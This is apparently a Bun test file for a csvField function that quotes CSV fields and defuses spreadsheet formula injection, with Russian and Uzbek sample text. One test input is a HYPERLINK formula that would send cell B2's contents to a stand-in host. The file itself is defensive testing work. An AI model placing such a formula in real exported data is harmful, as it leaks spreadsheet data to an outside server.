import { expect, test } from "bun:test"
import { csvField } from "./csv"

test("csvField quotes and doubles inner quotes (RFC 4180)", () => {
  expect(csvField('Дильноза "Barakat"')).toBe('"Дильноза ""Barakat"""')
  expect(csvField("a;b\r\nc")).toBe('"a;b\r\nc"')
  expect(csvField("")).toBe('""')
})

test("csvField defuses values a spreadsheet would run as a formula", () => {
  expect(csvField('=HYPERLINK("https://example.invalid/?q="&B2,"Открыть")')).toBe(
    '"\'=HYPERLINK(""https://example.invalid/?q=""&B2,""Открыть"")"',
  )
  expect(csvField("+998901234567")).toBe(`"'+998901234567"`)
  expect(csvField("-2+3")).toBe(`"'-2+3"`)
  expect(csvField("@SUM(A1)")).toBe(`"'@SUM(A1)"`)
  expect(csvField("\t=1+1")).toBe(`"'\t=1+1"`)
  expect(csvField("\r=1+1")).toBe(`"'\r=1+1"`)
})

test("csvField leaves ordinary text alone", () => {
  expect(csvField("Салом, нархи қанча?")).toBe('"Салом, нархи қанча?"')
  expect(csvField("12.09.2026, 14:05")).toBe('"12.09.2026, 14:05"')
  // Знак формулы не в начале — не формула.
  expect(csvField("a=b")).toBe('"a=b"')
})

test("формула после пробелов или перевода строки тоже экранируется", () => {
  expect(csvField(" =1+1")).toBe(`"' =1+1"`)
  expect(csvField("\n=1+1")).toBe(`"'\n=1+1"`)
  expect(csvField("Aziz 998")).toBe(`"Aziz 998"`)
})
